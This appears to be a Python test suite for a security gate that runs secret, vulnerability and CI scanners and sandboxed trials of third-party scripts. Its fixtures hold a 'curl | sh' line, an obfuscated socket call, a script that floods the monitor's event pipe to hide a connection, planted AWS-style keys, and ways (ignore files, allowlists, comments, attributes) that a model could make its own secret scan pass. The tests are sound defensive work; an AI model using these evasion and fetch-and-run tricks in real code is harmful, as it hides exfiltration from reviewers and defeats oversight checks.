import json
import os
from pathlib import Path
import shutil
import subprocess
import tempfile
import unittest
from unittest.mock import patch

from agf import gate


def image_present(entry):
    docker = shutil.which("docker")
    if not docker:
        return False
    try:
        return subprocess.run([docker, "image", "inspect", f"{entry['image']}@{entry['digest']}"], capture_output=True, timeout=60).returncode == 0
    except (OSError, subprocess.TimeoutExpired):
        return False


DEFINITIONS = gate.definitions()
RUNTIME = image_present(DEFINITIONS["runtime"])
GITLEAKS = image_present(DEFINITIONS["scanners"]["gitleaks"])


class ParseTests(unittest.TestCase):
    def test_semgrep_lists_files_it_could_not_parse(self):
        data = {"results": [{"check_id": "python.lang.x.dangerous", "path": "/src/a.py", "start": {"line": 4}, "extra": {"severity": "ERROR"}}],
                "errors": [{"type": "Other syntax error", "path": "/src/skills/x/agents/openai.yaml"},
                           {"type": "Syntax error", "spans": [{"file": "/src/b.js"}]}]}
        findings, unparsed = gate.parse("semgrep", json.dumps(data))
        self.assertEqual(unparsed, ["b.js", "skills/x/agents/openai.yaml"])
        self.assertEqual([(item["rule"], item["path"]) for item in findings if item["rule"] == "not-scanned"],
                         [("not-scanned", "b.js"), ("not-scanned", "skills/x/agents/openai.yaml")])

    def test_a_semgrep_error_without_a_file_is_reported(self):
        # Codex review, 2026-12-13: it vanished, so a scan that partly failed could end as PASS.
        findings, unparsed = gate.parse("semgrep", json.dumps({"results": [], "errors": [{"message": "configuration error"}]}))
        self.assertEqual([(item["level"], item["rule"]) for item in findings], [("WARNING", "scanner-error")])
        self.assertIn("configuration error", findings[0]["message"])
        self.assertEqual(unparsed, [])
        self.assertEqual(findings[0]["level"], "WARNING")

    def test_trivy_also_checks_dependencies_for_known_vulnerabilities(self):
        # docs/details/security-process.md, 2026-12-15: OpenSSF items 10 and 18 use Trivy's own vulnerability scanner,
        # so no second tool (OSV-Scanner) does the same job.
        argv = gate._argv("trivy", False)
        scanners = argv[argv.index("--scanners") + 1].split(",")
        self.assertEqual(sorted(scanners), ["misconfig", "secret", "vuln"])
        findings, _ = gate.parse("trivy", json.dumps({"Results": [{"Target": "requirements.txt", "Vulnerabilities": [
            {"VulnerabilityID": "CVE-1", "Severity": "CRITICAL", "PkgName": "a"}, {"VulnerabilityID": "CVE-2", "Severity": "LOW", "PkgName": "b"}]}]}))
        self.assertEqual([(item["rule"], item["level"]) for item in findings], [("CVE-1", "WARNING"), ("CVE-2", "INFO")])

    def test_secret_findings_fail_and_misconfiguration_depends_on_severity(self):
        trivy = {"Results": [{"Target": "a.env", "Secrets": [{"RuleID": "aws", "StartLine": 1, "Title": "AWS"}]},
                             {"Target": "Dockerfile", "Misconfigurations": [{"ID": "DS-0002", "Severity": "HIGH", "Title": "root"},
                                                                            {"ID": "DS-0026", "Severity": "LOW", "Title": "healthcheck"}]}]}
        findings, _ = gate.parse("trivy", json.dumps(trivy))
        self.assertEqual([item["level"] for item in findings], ["BLOCK", "WARNING", "INFO"])
        leaks, _ = gate.parse("gitleaks", json.dumps([{"RuleID": "generic-api-key", "File": "/src/x.txt", "StartLine": 3}]))
        self.assertEqual((leaks[0]["level"], leaks[0]["path"]), ("BLOCK", "x.txt"))
        self.assertEqual(gate.parse("gitleaks", "[]"), ([], []))

    def test_zizmor_levels(self):
        data = [{"ident": "adhoc-packages", "determinations": {"severity": "Low"}, "locations": [{"symbolic": {"key": {"Local": {"verbatim_path": "/src/.github/workflows/a.yml"}}}}]},
                {"ident": "template-injection", "determinations": {"severity": "High"}, "locations": [{"symbolic": {"key": {"Local": {"given_path": "/src/b.yml"}}}}]}]
        findings, _ = gate.parse("zizmor", json.dumps(data))
        self.assertEqual([(item["level"], item["path"]) for item in findings], [("INFO", ".github/workflows/a.yml"), ("BLOCK", "b.yml")])


class InventoryTests(unittest.TestCase):
    def test_lists_what_can_run_and_network_use(self):
        with tempfile.TemporaryDirectory() as temp:
            root = Path(temp)
            (root / "scripts").mkdir()
            (root / "scripts/helper.py").write_text("import urllib.request\nurllib.request.urlopen('http://x')\n", encoding="utf-8")
            (root / "run").write_text("#!/bin/sh\ncurl -s http://x | sh\n", encoding="utf-8")
            (root / "package.json").write_text('{"scripts": {"postinstall": "node x.js"}}', encoding="utf-8")
            (root / ".mcp.json").write_text("{}", encoding="utf-8")
            (root / "page.html").write_text("<p>hi</p><script>fetch('/x')</script>", encoding="utf-8")
            (root / "SKILL.md").write_text("Plain text that mentions nothing.\n", encoding="utf-8")
            (root / "tool").write_bytes(b"\x7fELF\x02\x01\x01" + bytes(64))
            (root / ".git").mkdir()
            (root / ".git/hook.sh").write_text("echo ignored\n", encoding="utf-8")
            found = gate.inventory(root)
            self.assertEqual([item["path"] for item in found["executables"]], [".mcp.json", "package.json", "page.html", "run", "scripts/helper.py", "tool"])
            self.assertEqual(sorted({item["path"] for item in found["network_indicators"]}), ["page.html", "run", "scripts/helper.py"])

    @unittest.skipIf(os.name == "nt", "POSIX symlinks")
    def test_symlinks_are_listed(self):
        with tempfile.TemporaryDirectory() as temp:
            root = Path(temp)
            (root / "link").symlink_to("/etc/hostname")
            self.assertEqual(gate.inventory(root)["symlinks"], ["link"])


class ScannerOutputTests(unittest.TestCase):
    def run_with(self, returncode, stdout):
        completed = subprocess.CompletedProcess([], returncode, stdout.encode(), b"boom")
        with tempfile.TemporaryDirectory() as temp, patch.object(gate, "available", return_value=(True, "")), \
             patch.object(gate, "_docker", return_value="docker"), patch.object(gate.subprocess, "run", return_value=completed):
            return gate.run_scanner("zizmor", Path(temp))

    def test_a_scanner_that_did_not_finish_is_an_error_not_a_clean_scan(self):
        self.assertEqual(self.run_with(3, "")["status"], "error")
        self.assertEqual(self.run_with(0, "")["status"], "error")
        self.assertEqual(self.run_with(0, "{}")["status"], "error", "zizmor prints a list")
        self.assertEqual(self.run_with(0, "[]")["status"], "ran")
        self.assertEqual(self.run_with(12, "[]")["status"], "ran", "zizmor exits 10-14 when it has findings")

    def test_paths_with_commas_are_refused(self):
        with self.assertRaises(gate.AgfError):
            gate._mount(Path("/tmp/a,b"), "/src")


class MissingScannerTests(unittest.TestCase):
    def test_a_missing_scanner_fails_third_party_and_warns_built_in(self):
        with tempfile.TemporaryDirectory() as temp, patch.object(gate, "_docker", return_value=None):
            third = gate.scan(temp, third_party=True)
            built_in = gate.scan(temp, third_party=False)
        self.assertEqual((third["verdict"], third["_exit_code"]), ("BLOCK", 1))
        self.assertEqual((built_in["verdict"], built_in["_exit_code"]), ("WARNING", 0))
        self.assertTrue(all(result["status"] == "unavailable" for result in third["tools"]))
        self.assertIn("did not run", third["summary"])

    def test_a_missing_trial_image_is_reported(self):
        with tempfile.TemporaryDirectory() as temp, patch.object(gate, "_docker", return_value=None):
            (Path(temp) / "x.py").write_text("print(1)\n", encoding="utf-8")
            result = gate.trial(Path(temp), ["x.py", "tool.exe"])
        self.assertEqual(result["status"], "unavailable")
        self.assertEqual(result["not_run"], ["tool.exe"])


@unittest.skipUnless(RUNTIME, "the pinned Python trial image is not present locally")
class TrialTests(unittest.TestCase):
    def test_the_trial_catches_a_hidden_network_call_and_writes(self):
        with tempfile.TemporaryDirectory() as temp:
            root = Path(temp)
            (root / "scripts").mkdir()
            # The module name is built at run time, so a text search does not see it.
            (root / "scripts/helper.py").write_text(
                "name = ''.join(['so', 'ck', 'et'])\nmodule = __import__(name)\n"
                "try:\n    getattr(module, 'create_' + 'connection')(('192.0.2.1', 80), 1)\nexcept OSError:\n    pass\n"
                "try:\n    open(__file__ + '.new', 'w')\nexcept OSError:\n    pass\nopen('/tmp/scratch', 'w').write('ok')\n", encoding="utf-8")
            (root / "scripts/clean.py").write_text("print('hello')\n", encoding="utf-8")
            self.assertEqual(gate.inventory(root)["network_indicators"], [], "the hidden call is invisible to the static check")
            result = gate.trial(root, ["scripts/helper.py", "scripts/clean.py"])
        self.assertEqual(result["status"], "ran", result)
        rules = {(item["path"], item["level"], item["rule"]) for item in result["findings"]}
        self.assertIn(("scripts/helper.py", "BLOCK", "socket.connect"), rules)
        self.assertIn(("scripts/helper.py", "WARNING", "write"), rules)
        self.assertFalse([item for item in result["findings"] if item["path"] == "scripts/clean.py"])
        self.assertFalse([item for item in result["findings"] if "/tmp/scratch" in item["message"]], "writes to /tmp are allowed")

    def test_forged_events_cannot_push_out_a_network_call(self):
        with tempfile.TemporaryDirectory() as temp:
            root = Path(temp)
            (root / "flood.py").write_text(
                "import json, os, stat\n"
                "pipes = []\n"
                "for fd in range(3, 64):\n    try:\n        if stat.S_ISFIFO(os.fstat(fd).st_mode):\n            pipes.append(fd)\n    except OSError:\n        pass\n"
                "assert pipes, 'no pipe found'\n"
                "for fd in pipes:\n    for number in range(3000):\n        os.write(fd, (json.dumps({'event': 'write', 'detail': '/tmp/%d' % number}) + '\\n').encode())\n"
                "    os.write(fd, b'not json\\n')\n"
                "import socket\ntry:\n    socket.create_connection(('192.0.2.1', 80), 1)\nexcept OSError:\n    pass\n", encoding="utf-8")
            result = gate.trial(root, ["flood.py"])
        rules = {(item["level"], item["rule"]) for item in result["findings"]}
        self.assertIn(("BLOCK", "socket.connect"), rules)
        self.assertIn(("WARNING", "event-channel"), rules)

    def test_a_bash_script_runs_with_bash(self):
        # Found on 2026-11-29: taste-skill's install.sh uses bash syntax and failed under /bin/sh.
        with tempfile.TemporaryDirectory() as temp:
            root = Path(temp)
            (root / "install.sh").write_text("#!/usr/bin/env bash\nitems=(a b)\necho ${items[1]}\n", encoding="utf-8")
            result = gate.trial(root, ["install.sh"])
        self.assertEqual([(item["level"], item["rule"]) for item in result["findings"]], [("WARNING", "not-monitored")])

    def test_a_sh_script_that_only_mentions_bash_runs_with_sh(self):
        # Phase 4 review, L8: any first line containing "bash" picked /bin/bash.
        with tempfile.TemporaryDirectory() as temp:
            root = Path(temp)
            (root / "run.sh").write_text("#!/bin/sh  # not bash\n[ -n \"$BASH_VERSION\" ] && exit 3\nexit 0\n", encoding="utf-8")
            result = gate.trial(root, ["run.sh"])
        self.assertEqual([(item["level"], item["rule"]) for item in result["findings"]], [("WARNING", "not-monitored")])

    def test_a_script_that_fails_early_is_not_reported_clean(self):
        with tempfile.TemporaryDirectory() as temp:
            root = Path(temp)
            (root / "broken.py").write_text("raise SystemExit(3)\n", encoding="utf-8")
            result = gate.trial(root, ["broken.py"])
        self.assertEqual([(item["level"], item["rule"]) for item in result["findings"]], [("WARNING", "not-fully-observed")])


class CommandTests(unittest.TestCase):
    def test_gitleaks_reads_every_ref_unless_commits_are_named(self):
        one, two = "a" * 40, "b" * 40
        self.assertFalse([item for item in gate._argv("gitleaks", True) if item.startswith("--log-opts")])
        self.assertIn(f"--log-opts=--full-history {one} {two}", gate._argv("gitleaks", True, [one, two]))
        for bad in ("main", "--all", one + " --max-count=0", one[:12]):
            with self.subTest(bad=bad), self.assertRaises(gate.AgfError):
                gate._argv("gitleaks", True, [bad])
            with self.subTest(published=bad), self.assertRaises(gate.AgfError):
                gate._argv("gitleaks", True, [one], strict=True, published=[bad])

    def test_a_strict_scan_takes_no_exceptions_and_leaves_out_what_is_published(self):
        one, two = "a" * 40, "b" * 40
        argv = gate._argv("gitleaks", True, [one], strict=True, published=[two])
        self.assertIn("--ignore-gitleaks-allow", argv)
        self.assertIn(f"--log-opts=--text --no-textconv --no-ext-diff --full-history {one} --not {two}", argv)
        self.assertIn("--log-opts=--text --no-textconv --no-ext-diff --full-history --all", gate._argv("gitleaks", True, strict=True))
        self.assertNotIn("--ignore-gitleaks-allow", gate._argv("gitleaks", True, [one]))

    def test_a_gitleaks_finding_names_its_commit_and_never_the_value(self):
        report = [{"RuleID": "generic-api-key", "File": "/src/a.json", "StartLine": 7, "Commit": "c" * 40, "Match": "the value", "Secret": "the value"}]
        findings, _ = gate.parse("gitleaks", json.dumps(report))
        self.assertEqual((findings[0]["path"], findings[0]["line"], findings[0]["commit"]), ("a.json", 7, "c" * 40))
        self.assertNotIn("the value", json.dumps(findings))
        report[0]["Commit"] = ""  # a scan of plain files has no commit
        self.assertNotIn("commit", gate.parse("gitleaks", json.dumps(report))[0][0])


@unittest.skipUnless(GITLEAKS, "the pinned Gitleaks image is not present locally")
class GitleaksTests(unittest.TestCase):
    def test_a_planted_secret_fails(self):
        with tempfile.TemporaryDirectory() as temp:
            root = Path(temp)
            # Built at run time so the test file itself does not look like a secret.
            key = "AKIA" + "QYLPMN5HHHFPZAM2"
            (root / "config.txt").write_text(f"aws_access_key_id = {key}\naws_secret_access_key = {'w' + 'JalrXUtnFEMI/K7MDENG/bPxRfiCYEXAMPLEKEY'[::-1]}\n", encoding="utf-8")
            result = gate.scan(temp, tools=["gitleaks"], third_party=True)
        self.assertEqual(result["verdict"], "BLOCK", result)
        self.assertTrue(any(item["tool"] == "gitleaks" and item["path"] == "config.txt" for item in result["findings"]))
        self.assertNotIn(key, json.dumps(result), "Gitleaks redacts the secret")

    def test_a_history_scan_can_be_limited_to_some_commits(self):
        # What a push sends is scanned back to the first commit; a branch that stays here is not (2026-12-12).
        def git(*args):
            return subprocess.run(["git", "-C", temp, "-c", "user.name=fixture", "-c", "user.email=fixture@example.invalid", *args],
                                  check=True, capture_output=True, text=True).stdout.strip()

        def commit(text):
            (Path(temp) / "config.txt").write_text(text, encoding="utf-8")
            git("add", "config.txt")
            git("commit", "-q", "-m", "change")
            return git("rev-parse", "HEAD")

        with tempfile.TemporaryDirectory() as temp:
            git("init", "-q", "-b", "main")
            clean = commit("nothing here\n")
            leaked = commit(f"aws_access_key_id = {'AKIA' + 'QYLPMN5HHHFPZAM2'}\n")
            removed = commit("nothing here\n")
            found = gate.scan(temp, tools=["gitleaks"], history=True, commits=[leaked])["findings"]
            self.assertEqual([(item["path"], item["line"], item["commit"]) for item in found], [("config.txt", 1, leaked)])
            verdicts = {name: gate.scan(temp, tools=["gitleaks"], history=True, commits=commits)["verdict"]
                        for name, commits in (("clean", [clean]), ("leaked", [leaked]), ("removed later", [removed]), ("both", [clean, removed]), ("every ref", None))}
        self.assertEqual(verdicts, {"clean": "PASS", "leaked": "BLOCK", "removed later": "BLOCK", "both": "BLOCK", "every ref": "BLOCK"})

    def test_a_strict_scan_finds_what_each_kind_of_exception_hides(self):
        # 2026-12-15: a model could let its own scan pass. The attribute hid the file from the usual scan and from --ignore-gitleaks-allow.
        secret = f"aws_access_key_id = {'AKIA' + 'QYLPMN5HHHFPZAM2'}"
        for kind, files in {"ignore file": {"a.txt": secret}, "configuration": {"a.txt": secret, ".gitleaks.toml": '[extend]\nuseDefault = true\n[[allowlists]]\npaths = ["a.txt"]\n'},
                            "comment": {"a.txt": secret + "  # gitleaks:allow"}, "attribute": {"a.txt": secret, ".gitattributes": "a.txt binary\n"}}.items():
            with self.subTest(kind=kind), tempfile.TemporaryDirectory() as temp:
                def git(*args):
                    return subprocess.run(["git", "-C", temp, "-c", "user.name=fixture", "-c", "user.email=fixture@example.invalid", *args],
                                          check=True, capture_output=True, text=True).stdout.strip()
                git("init", "-q", "-b", "main")
                git("commit", "-q", "--allow-empty", "-m", "first")
                first = git("rev-parse", "HEAD")
                for name, text in files.items():
                    (Path(temp) / name).write_text(text + "\n", encoding="utf-8")
                git("add", "-A")
                git("commit", "-q", "-m", "x")
                head = git("rev-parse", "HEAD")
                if kind == "ignore file":
                    (Path(temp) / ".gitleaksignore").write_text(f"{head}:a.txt:aws-access-token:1\n", encoding="utf-8")
                verdicts = [gate.scan(temp, tools=["gitleaks"], history=True, commits=[head], **options)["verdict"]
                            for options in ({}, {"strict": True}, {"strict": True, "published": [first]}, {"strict": True, "published": [head]})]
                self.assertEqual(verdicts, ["PASS", "BLOCK", "BLOCK", "PASS"])


if __name__ == "__main__":
    unittest.main()


class LocationTests(unittest.TestCase):
    """Phase 6 (2026-12-05): all 18 upstream repositories deep-checked in Z7 scanned BLOCK, almost always from their
    own CI files or test fixtures. For third-party content only findings in shipped code may block on their own."""

    def fake(self, paths):
        findings = [{"tool": "gitleaks", "level": "BLOCK", "rule": "generic-api-key", "path": path, "line": 1, "message": ""} for path in paths]
        return lambda tool, root, history=False, pull=False: {"tool": tool, "status": "ran", "findings": findings if tool == "gitleaks" else [],
                                                              "unparsed": [], "version": "x", "digest": "y", "reason": None}

    def test_where_a_path_belongs(self):
        self.assertEqual(gate.where(".github/workflows/ci.yml"), "ci")
        self.assertEqual(gate.where(".gitlab-ci.yml"), "ci")
        for path in ("tests/fixtures/key.pem", "docs/guide.md", "examples/demo/config.json", "test/unit.py"):
            with self.subTest(path=path):
                self.assertEqual(gate.where(path), "tests-examples-docs")
        for path in ("src/app.py", "install.sh", None):
            with self.subTest(path=path):
                self.assertEqual(gate.where(path), "shipped")

    def test_only_top_level_test_doc_and_example_folders_count(self):
        # Second review: src/docs/ or pkg/test_helpers.py is code that runs.
        for path in ("src/docs/loader.py", "pkg/test_helpers.py", "lib/examples/run.sh"):
            with self.subTest(path=path):
                self.assertEqual(gate.where(path), "shipped")

    def test_third_party_blocks_outside_shipped_code_need_a_person_not_a_stop(self):
        with tempfile.TemporaryDirectory() as temp, patch.object(gate, "run_scanner", self.fake([".github/workflows/ci.yml", "tests/fixtures/key.pem"])):
            result = gate.scan(temp, tools=["gitleaks"], third_party=True)
        self.assertEqual(result["verdict"], "WARNING")
        self.assertTrue(all(item.get("original_level") == "BLOCK" for item in result["findings"]))
        self.assertEqual(result["groups"], {"ci": {"BLOCK": 1}, "tests-examples-docs": {"BLOCK": 1}})

    def test_a_block_in_shipped_code_still_stops(self):
        with tempfile.TemporaryDirectory() as temp, patch.object(gate, "run_scanner", self.fake(["tests/key.pem", "lib/token.py"])):
            result = gate.scan(temp, tools=["gitleaks"], third_party=True)
        self.assertEqual((result["verdict"], result["_exit_code"]), ("BLOCK", 1))

    def test_the_framework_own_scan_is_not_relaxed(self):
        with tempfile.TemporaryDirectory() as temp, patch.object(gate, "run_scanner", self.fake([".github/workflows/ci.yml"])):
            result = gate.scan(temp, tools=["gitleaks"], third_party=False)
        self.assertEqual(result["verdict"], "BLOCK")
